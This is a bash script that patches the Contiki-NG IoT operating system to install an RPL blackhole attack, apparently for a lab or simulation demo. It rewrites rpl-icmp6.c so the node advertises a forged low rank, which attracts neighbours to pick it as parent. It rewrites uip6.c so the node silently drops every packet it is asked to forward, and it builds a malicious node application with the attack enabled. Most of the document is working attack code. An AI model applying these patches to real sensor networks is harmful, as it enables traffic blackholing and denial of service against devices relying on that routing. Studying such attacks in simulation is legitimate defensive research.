#!/bin/bash
#
# setup-attack.sh  --  Install the RPL BLACKHOLE attack into Contiki-NG.
#
# Blackhole = ATTRACT (forge a low rank so neighbours pick us as parent)
#           + DROP   (silently discard every packet we are asked to forward).
#
# Run INSIDE the contiki-ng Docker container:
#     bash /mnt/rpl/attack/setup-attack.sh
#
# Safe to run more than once (idempotent).
#
set -e

CONTIKI="${CONTIKI:-/home/user/contiki-ng}"
ICMP="$CONTIKI/os/net/routing/rpl-lite/rpl-icmp6.c"
UIP="$CONTIKI/os/net/ipv6/uip6.c"
ATTACK_DIR="$CONTIKI/examples/rpl-blackhole"

echo ">>> Contiki-NG at: $CONTIKI"

# --- 1. ATTRACT: forge a low rank in the outgoing DIO ----------------------
if grep -q "BLACKHOLE_ATTACK" "$ICMP"; then
  echo ">>> rpl-icmp6.c already patched. Skipping."
else
  cp "$ICMP" "$ICMP.bak"
  perl -0777 -i -pe '
    s{
      set16\(buffer,\ pos,\s*
      rpl_get_leaf_only\(\)\ \?\ RPL_INFINITE_RANK\ :\ curr_instance\.dag\.rank\);
    }{#ifdef BLACKHOLE_ATTACK
    /* Blackhole step 1 (ATTRACT): advertise a forged, very low rank so
       neighbours believe we are next to the root and pick us as parent. */
    set16(buffer, pos, 256);
#else
    set16(buffer, pos,
          rpl_get_leaf_only() ? RPL_INFINITE_RANK : curr_instance.dag.rank);
#endif}x
  ' "$ICMP"
  if grep -q "BLACKHOLE_ATTACK" "$ICMP"; then
    echo ">>> rpl-icmp6.c patched (forged rank)."
  else
    echo "!!! RANK PATCH FAILED -- restoring, see attack/manual-patch.md"
    cp "$ICMP.bak" "$ICMP"; exit 1
  fi
fi

# --- 2. DROP: discard any packet this node should forward ------------------
if grep -q "BLACKHOLE_ATTACK" "$UIP"; then
  echo ">>> uip6.c already patched. Skipping."
else
  cp "$UIP" "$UIP.bak"
  perl -0777 -i -pe '
    s{(\n\s*LOG_INFO\("Forwarding packet to next hop, dest: "\);)}{\n#ifdef BLACKHOLE_ATTACK
      /* Blackhole step 2 (DROP): silently discard traffic we must relay. */
      LOG_WARN("BLACKHOLE: dropping forwarded packet\\n");
      goto drop;
#endif$1}
  ' "$UIP"
  if grep -q "BLACKHOLE_ATTACK" "$UIP"; then
    echo ">>> uip6.c patched (drop forwarded packets)."
  else
    echo "!!! DROP PATCH FAILED -- restoring, see attack/manual-patch.md"
    cp "$UIP.bak" "$UIP"; exit 1
  fi
fi

# --- 3. Malicious node application = copy of rpl-udp + the attack flag ------
if [ ! -d "$ATTACK_DIR" ]; then
  echo ">>> Creating malicious node app at examples/rpl-blackhole"
  cp -r "$CONTIKI/examples/rpl-udp" "$ATTACK_DIR"
fi
if ! grep -q "BLACKHOLE_ATTACK" "$ATTACK_DIR/Makefile"; then
  {
    echo ""
    echo "# --- Blackhole attack: activate forged rank + packet dropping ---"
    echo "CFLAGS += -DBLACKHOLE_ATTACK=1"
    echo "CFLAGS += -DLOG_CONF_LEVEL_RPL=LOG_LEVEL_INFO"
    echo "CFLAGS += -DLOG_CONF_LEVEL_IPV6=LOG_LEVEL_WARN"
  } >> "$ATTACK_DIR/Makefile"
fi

# --- 4. Make honest nodes log their RPL parent choices (for the demo) ------
if ! grep -q "LOG_CONF_LEVEL_RPL" "$CONTIKI/examples/rpl-udp/Makefile"; then
  {
    echo ""
    echo "# For the demo: show RPL rank / parent decisions in the log"
    echo "CFLAGS += -DLOG_CONF_LEVEL_RPL=LOG_LEVEL_INFO"
  } >> "$CONTIKI/examples/rpl-udp/Makefile"
fi

echo ""
echo ">>> Blackhole attack installed successfully."
echo ">>> Honest sink   : examples/rpl-udp/udp-server.c"
echo ">>> Honest sensors: examples/rpl-udp/udp-client.c"
echo ">>> ATTACKER node : examples/rpl-blackhole/udp-client.c  (attracts, then drops)"
